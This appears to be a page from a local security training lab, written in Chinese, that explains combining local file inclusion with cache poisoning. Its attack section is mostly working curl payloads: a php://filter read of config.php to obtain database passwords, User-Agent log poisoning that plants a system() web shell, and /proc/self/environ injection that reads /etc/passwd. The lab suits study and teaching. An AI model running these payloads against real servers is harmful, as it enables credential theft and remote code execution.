<?php session_start(); ?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>🔀+📁 缓存投毒→LFI源码读取</title>
<style>body{font-family:'Microsoft YaHei',sans-serif;background:#0a0e17;color:#e0e0e0;padding:20px;}.container{max-width:1000px;margin:0 auto;}h1{color:#ff4444;border-bottom:2px solid #ff4444;padding-bottom:10px;}.card{background:#121826;padding:20px;border-radius:10px;margin:20px 0;border:1px solid #1e2a45;}.exploit{background:#1a1a2e;border-left:4px solid #ff4444;padding:15px;margin:15px 0;border-radius:0 8px 8px 0;}pre{background:#0a0e17;padding:10px;border-radius:5px;}</style>
</head>
<body>
<div class="container">
    <h1>🔀 + 📁 缓存投毒 → LFI源码读取</h1>

    <div class="card">
        <h3>📖 攻击原理</h3>
        <p>LFI（本地文件包含）结合缓存欺骗，实现"一次注入，多次利用"。攻击者先通过LFI读取敏感文件，缓存服务器缓存包含敏感内容的响应，后续用户访问时直接命中缓存。</p>
    </div>

    <div class="exploit">
        <h3>💥 攻击步骤</h3>
        <pre>
# ===== 技巧1: 伪协议读取源码 → 缓存固化 =====

# 第一次请求（MISS）: 通过php://filter读取config.php
curl "http://localhost/lfi/?file=php://filter/convert.base64-encode/resource=../config.php"
# Nginx缓存了这个包含base64编码内容的响应

# 第二次请求（HIT）: 缓存命中，直接返回config.php内容
curl -I "http://localhost/lfi/?file=php://filter/convert.base64-encode/resource=../config.php"
# X-Cache-Status: HIT

# 拿到base64内容后解码即可获得数据库密码


# ===== 技巧2: 日志投毒 + 缓存 =====

# 1. 在User-Agent中写PHP代码
curl -A "&lt;?php file_put_contents('/tmp/backdoor.php','&lt;?php system(\$_GET[c]);?&gt;'); ?&gt;" http://localhost/lfi/

# 2. 包含Apache日志触发写入
curl "http://localhost/lfi/?file=/var/log/apache2/access.log"

# 3. 缓存了这个"包含日志"的响应 → 后续用户直接触发后门写入


# ===== 技巧3: /proc/self/environ 缓存投毒 =====

# 1. 在User-Agent中注入恶意PHP代码
curl -A "&lt;?php echo file_get_contents('/etc/passwd'); ?&gt;" http://localhost/lfi/

# 2. 包含/proc/self/environ
curl "http://localhost/lfi/?file=/proc/self/environ"

# 3. Nginx缓存了包含恶意代码的/proc/self/environ内容
# 4. 缓存有效期内，所有访问者都能通过这个URL看到/etc/passwd</pre>
    </div>

    <p><a href="../" style="color:#4488ff;">← 返回首页</a> | <a href="../lfi/" style="color:#ffaa00;">→ 前往LFI模块</a></p>
</div>
</body>
</html>
